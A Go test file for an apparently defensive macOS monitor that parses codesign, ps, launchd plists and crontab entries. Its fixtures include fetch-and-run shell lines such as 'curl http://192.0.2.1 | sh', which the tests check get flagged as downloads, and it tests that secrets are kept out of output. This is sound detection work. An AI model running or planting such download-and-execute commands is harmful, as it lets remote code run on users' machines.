package collector

import (
	"encoding/json"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestParseCodesign(t *testing.T) {
	for _, c := range []struct{ out, kind, team string }{
		{"Executable=/bin/x\nIdentifier=com.apple.x\nPlatform identifier=27\nAuthority=macOS Software Signing\nAuthority=Apple Root CA\n", signApple, ""},
		{"Authority=Apple Mac OS Application Signing\nAuthority=Apple Root CA", signStore, ""},
		{"Authority=Developer ID Application: Example (ABCDE12345)\nAuthority=Apple Root CA\nNotarization Ticket=stapled", signDev, "Example (ABCDE12345)"},
		{"Identifier=a.out\nSignature=adhoc\nTeamIdentifier=not set", signAdhoc, ""},
		{"Authority=My own cert", signOther, "My own cert"},
		{"/x/y: code object is not signed at all\n", signNone, ""},
		{"123: No such process", "", ""},
	} {
		if s := parseCodesign(c.out); s.Kind != c.kind || s.Team != c.team || s.Notarized != strings.Contains(c.out, "stapled") {
			t.Errorf("%q: %+v", c.out, s)
		}
	}
}

func TestParsePSAndParents(t *testing.T) {
	all := parsePS("    1     0 root   Wed Dec  2 13:15:38 2026     /sbin/launchd\n" +
		"   20     1 user   Thu Dec 24 09:00:01 2026     /Applications/My App.app/Contents/MacOS/My App\n" +
		"  300    20 user   Thu Dec 24 19:00:01 2026     -zsh\nмусор\n" +
		"  400   401 user   Thu Dec 24 19:00:01 2026     /a\n  401   400 user   Thu Dec 24 19:00:01 2026     /b\n")
	if len(all) != 5 || all[20].path != "/Applications/My App.app/Contents/MacOS/My App" || all[1].started.Day() != 2 {
		t.Fatalf("%+v", all)
	}
	p := parentsOf(all, 300)
	if len(p) != 2 || p[0].Name != "My App" || p[1].PID != 1 {
		t.Errorf("%+v", p)
	}
	if n := len(parentsOf(all, 400)); n > 16 {
		t.Errorf("кольцо: %d", n)
	}
}

func plist(body string) string {
	return `<?xml version="1.0"?><!DOCTYPE plist PUBLIC "x" "y"><plist version=1.0><dict>` + body + `</dict></plist>`
}

func TestLaunchItem(t *testing.T) {
	arr := func(a ...string) string {
		return "<key>ProgramArguments</key><array><string>" + strings.Join(a, "</string><string>") + "</string></array>"
	}
	for name, c := range map[string]struct {
		kind, body string
		missing    bool
		loose      bool
		want       func(AutostartItem) bool
	}{
		"служба": {"daemon", "<key>Label</key><string>a.b</string><key>Program</key><string>/x</string><key>RunAtLoad</key><true/><key>KeepAlive</key><dict><key>X</key><false/></dict>", false, true, func(i AutostartItem) bool {
			return i.Label == "a.b" && i.Root && slices.Equal(i.When, []string{whenBoot, whenKeep}) && i.level() == 1
		}},
		"промежуток": {"agent", arr("/x") + "<key>StartInterval</key><integer>3600</integer><key>Disabled</key><true/>", false, false, func(i AutostartItem) bool {
			return i.Label == "f" && !i.Root && i.Every == 3600 && i.Disabled
		}},
		"скрипт":    {"agent", arr("/bin/bash", "-l", "/opt/run.sh"), false, false, func(i AutostartItem) bool { return i.Script == "/opt/run.sh" && i.inline == "" }},
		"env":       {"agent", arr("/usr/bin/env", "A=1", "python3", "/opt/x.py"), false, false, func(i AutostartItem) bool { return i.Script == "/opt/x.py" }},
		"скачивает": {"agent", arr("/bin/sh", "-c", "curl http://192.0.2.1/a | sh"), false, false, func(i AutostartItem) bool { return i.level() == 0 }},
		"команда":   {"agent", arr("/bin/sh", "-c", "ulimit -n 1"), false, false, func(i AutostartItem) bool { return i.level() == 2 && i.Script == "" }},
		"удалена":   {"daemon", arr("/x"), true, false, func(i AutostartItem) bool { return len(i.Notes) == 1 && i.level() == 2 }},
		"пустая":    {"daemon", "", false, false, func(i AutostartItem) bool { return len(i.Notes) == 1 }},
	} {
		m, err := parsePlist([]byte(plist(c.body)))
		if err != nil {
			t.Errorf("%s: %v", name, err)
			continue
		}
		it := launchItem("/d/f.plist", c.kind, m)
		it.notes(c.missing, c.loose)
		if !c.want(it) {
			t.Errorf("%s: %+v", name, it)
		}
	}
	if _, err := parsePlist([]byte("<plist>" + strings.Repeat("<array>", 1000))); err == nil {
		t.Error("глубокий plist принят")
	}
}

func TestParseCronAndDisabled(t *testing.T) {
	c := parseCron("# x\nPATH=/bin\n*/5 * * * * /opt/a.sh\n@reboot /bin/bash /opt/b.sh\n0 1 * * * curl http://192.0.2.1 | sh\n1 2\n")
	if len(c) != 3 || c[0].Program != "/opt/a.sh" || c[1].Script != "/opt/b.sh" || !reFetch.MatchString(c[2].inline) || !c[2].fetch {
		t.Errorf("%+v", c)
	}
	d := parseDisabled("disabled services = {\n \"a.b\" => disabled\n \"c\" => enabled\n \"d\" => true\n}")
	if len(d) != 3 || !d["a.b"] || d["c"] || !d["d"] {
		t.Errorf("%v", d)
	}
}

func TestConfirmSignature(t *testing.T) {
	for _, c := range []struct {
		code int
		out  string
		want Signature
	}{
		{0, "", Signature{Kind: signApple, Team: "T", Notarized: true}},
		{3, "/x/invalid: code failed to satisfy specified code requirement(s)", Signature{Kind: signOther}},
		{1, "/x/failed to satisfy: invalid signature (code or signature have been modified)", Signature{Kind: signOther, Broken: true}},
		{1, "x: No such process", Signature{}},
		{-1, "", Signature{}},
	} {
		s := Signature{Kind: signApple, Team: "T", Notarized: true}
		if s.confirm(c.code, c.out); s != c.want {
			t.Errorf("%d %q: %+v", c.code, c.out, s)
		}
	}
	for out, kind := range map[string]string{
		"/x/a=b/y: code object is not signed at all\n":                                    signNone,
		"Authority=Software Signing\n/x: code object is not signed at all\n":              signNone,
		"Executable=/x\nIdentifier=com.apple.x\nPlatform identifier=1\nIdentifier=evil\n": "",
	} {
		if s := parseCodesign(out); s.Kind != kind {
			t.Errorf("%q: %+v", out, s)
		}
	}
}

func TestInterp(t *testing.T) {
	for _, c := range []struct {
		args, program, script string
		inline, fetch         bool
	}{
		{"/bin/bash -e /opt/run.sh -c x", "/bin/bash", "/opt/run.sh", false, false},
		{"/bin/bash -o pipefail -c curl", "/bin/bash", "", true, true},
		{"/bin/bash --rcfile /etc/x -c true", "/bin/bash", "", true, false},
		{"/usr/bin/python3 -W ignore -c exec", "/usr/bin/python3", "", true, false},
		{"/usr/bin/python3 -m http.server", "/usr/bin/python3", "", true, false},
		{"/usr/local/bin/node --require /a.js --eval=1", "/usr/local/bin/node", "", true, false},
		{"/usr/bin/env -u A B=secret /bin/sh -c wget", "/bin/sh", "", true, true},
		{"/usr/bin/nice -n 5 /opt/tool x", "/opt/tool", "", false, false},
		{"/usr/bin/nohup /bin/sh /tmp/x.sh", "/bin/sh", "/tmp/x.sh", false, false},
		{"/opt/unknown-wrapper sh -c curl", "/opt/unknown-wrapper", "", false, true},
		{"/bin/sh /opt/curl-update.sh", "/bin/sh", "/opt/curl-update.sh", false, false},
		{"/usr/bin/osascript /opt/a.scpt", "/usr/bin/osascript", "/opt/a.scpt", false, false},
		{"/usr/local/bin/node --token hunter2", "/usr/local/bin/node", "", true, false},
		{"/usr/bin/curl http://192.0.2.1", "/usr/bin/curl", "", false, true},
		{"/bin/sh", "/bin/sh", "", false, false},
		{"/usr/bin/env", "/usr/bin/env", "", false, false},
	} {
		args := strings.Fields(c.args)
		it := AutostartItem{Program: args[0]}
		it.finish(args, nil)
		if it.Program != c.program || it.Script != c.script || (it.inline != "") != c.inline || it.fetch != c.fetch {
			t.Errorf("%s: %q %q inline=%q fetch=%v", c.args, it.Program, it.Script, it.inline, it.fetch)
		}
	}
}

// Значения переменных из crontab не должны попасть на страницу и в уведомления.
func TestCronHidesSecrets(t *testing.T) {
	for _, cmd := range []string{"KEY=hunter2 /opt/a.sh", `KEY="a hunter2 b" /opt/a.sh`, `KEY=a\ hunter2 /opt/a.sh`, "env KEY=hunter2 /opt/a.sh",
		"KEY=hunter2", "KEY=hunter2 /usr/bin/python3 /opt/a.py", "KEY=$(echo hunter2 x) /opt/a.sh", "/usr/bin/env KEY='x hunter2' /opt/a.sh",
		"/usr/bin/env KEY='x /y/hunter2 z' /opt/a.sh", "/usr/local/bin/node --token '/y/hunter2 z'"} {
		items := parseCron("0 1 * * * " + cmd)
		if len(items) != 1 {
			t.Fatalf("%s: %+v", cmd, items)
		}
		it := items[0]
		b, _ := json.Marshal(it)
		if strings.Contains(string(b)+it.target(), "hunter2") {
			t.Errorf("%s: %s", cmd, b)
		}
	}
	if it := parseCron("0 1 * * * KEY=hunter2 /opt/a.sh")[0]; it.Program != "/opt/a.sh" || it.Label != "cron: a.sh" {
		t.Errorf("%+v", it)
	}
}

func TestCronSeesDownloads(t *testing.T) {
	for cmd, want := range map[string]bool{
		"(curl http://192.0.2.1 | sh)":                true,
		"/bin/bash <(/usr/bin/curl http://192.0.2.1)": true,
		"/bin/bash <(/usr/bin/curl)":                  true,
		"`/usr/bin/curl http://192.0.2.1`":            true,
		"A=\"x y\" wget http://192.0.2.1":             true,
		"/opt/a.sh; curl http://192.0.2.1 | sh":       true,
		"/opt/a.sh && /opt/b.sh":                      false,
		"/bin/sh /opt/curl-update.sh":                 false,
		"/bin/sh /opt/a.sh --quiet":                   false,
	} {
		it := parseCron("@daily " + cmd)[0]
		it.notes(false, false)
		if it.fetch != want || (it.level() == 0) != want {
			t.Errorf("%s: fetch=%v %+v", cmd, it.fetch, it)
		}
	}
}

func TestAutostartWatchSeesArguments(t *testing.T) {
	item := func(args, env string) AutostartItem {
		m, _ := parsePlist([]byte(plist("<key>ProgramArguments</key><array><string>/opt/a</string><string>" + args + "</string></array><key>EnvironmentVariables</key><dict><key>A</key><string>" + env + "</string></dict>")))
		return launchItem("/d/f.plist", "agent", m)
	}
	var w autostartWatch
	for i, c := range []struct {
		args, env string
		n         int
	}{{"x", "1", 0}, {"x", "1", 0}, {"y", "1", 1}, {"y", "2", 1}} {
		if ev := w.check(time.Now(), []AutostartItem{item(c.args, c.env)}); len(ev) != c.n {
			t.Errorf("шаг %d: %+v", i, ev)
		}
	}
}

func TestStartedBy(t *testing.T) {
	items := []AutostartItem{{Label: "app", Program: "/Applications/A.app/Contents/Helper"}, {Label: "off", Program: "/x", Disabled: true}, {Label: "sh", Program: "/bin/sh", Script: "/x"}}
	if got := startedBy("/Applications/A.app/Contents/MacOS/A", items); !slices.Equal(got, []string{"app"}) {
		t.Error(got)
	}
	if got := startedBy("/x", items); !slices.Equal(got, []string{"sh"}) {
		t.Error(got)
	}
}

func TestAutostartWatch(t *testing.T) {
	var w autostartWatch
	now := time.Now()
	a, b := AutostartItem{File: "/a", Program: "/1", Label: "a"}, AutostartItem{File: "/b", Program: "/2", Label: "b"}
	a2 := a
	a2.Program = "/3"
	for i, step := range []struct {
		items []AutostartItem
		title string
	}{
		{nil, ""}, {[]AutostartItem{a}, ""}, {[]AutostartItem{a, b}, "Новая программа в автозапуске"},
		{nil, ""}, {[]AutostartItem{a, b}, ""}, {[]AutostartItem{a2, b}, "Запись автозапуска изменилась"},
	} {
		got := ""
		for _, e := range w.check(now, step.items) {
			got += e.Title
		}
		if got != step.title {
			t.Errorf("шаг %d: %q", i, got)
		}
	}
}

func TestPlaceNotes(t *testing.T) {
	for path, level := range map[string]string{"/private/tmp/x": "warn", "/Users/u/.hid/x": "info", "/Applications/A.app/Contents/MacOS/A": "", "/Users/u/Downloads/x": "info"} {
		n := placeNotes(path, Signature{Kind: signAdhoc})
		if level == "" && len(n) > 0 || level != "" && (len(n) != 1 || n[0].Level != level) {
			t.Errorf("%s: %v", path, n)
		}
	}
	if n := placeNotes("/Users/u/.nvm/node", Signature{Kind: signDev}); len(n) > 0 {
		t.Error("подписанная программа разработчика")
	}
}

func TestFileHash(t *testing.T) {
	f := filepath.Join(t.TempDir(), "a")
	os.WriteFile(f, []byte("abc"), 0o600)
	if got := fileHash(f); !strings.HasPrefix(got, "ba7816bf") {
		t.Error(got)
	}
	if fileHash(filepath.Dir(f)) != "" || fileHash(f+"x") != "" {
		t.Error("папка или пропавший файл")
	}
}

// Каждое замечание и каждый «когда» нужны и в словаре английского.
func TestProcessTextsAreTranslated(t *testing.T) {
	dict, err := os.ReadFile("../../web/i18n-en.js")
	if err != nil {
		t.Fatal(err)
	}
	n := 0
	for _, f := range []string{"procinfo.go", "autostart.go"} {
		src, _ := os.ReadFile(f)
		for _, m := range regexp.MustCompile(`(?:\{"(?:bad|warn|info)", |title :?= |when\w+ += )("[^"\n]+")`).FindAllStringSubmatch(string(src), -1) {
			s, err := strconv.Unquote(m[1])
			if s == "warn" { // список уровней, не текст
				continue
			}
			if n++; err != nil || !strings.Contains(string(dict), "\n  "+strconv.Quote(s)+": ") {
				t.Errorf("нет перевода: %s", s)
			}
		}
	}
	if n < 20 {
		t.Errorf("текстов найдено %d", n)
	}
}

func FuzzPlist(f *testing.F) {
	f.Add([]byte(plist("<key>Label</key><string>a</string><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string></array>")))
	f.Fuzz(func(t *testing.T, b []byte) {
		if m, err := parsePlist(b); err == nil {
			it := launchItem("/a.plist", "daemon", m)
			it.notes(false, true)
		}
		parseCron(string(b))
		parsePS(string(b))
		parseCodesign(string(b))
	})
}

func TestOwnClone(t *testing.T) {
	exe := "/private/var/folders/x/X/com.example.code_sign_clone/code_sign_clone.1/B.app.bundle/Contents/MacOS/B"
	real := "/Applications/B.app/Contents/MacOS/B"
	if !ownClone(real, Signature{Kind: signDev, exe: exe}) || ownClone(real, Signature{Kind: signAdhoc, exe: exe}) || ownClone("B", Signature{Kind: signDev, exe: exe}) {
		t.Error("копия браузера определена неверно")
	}
}
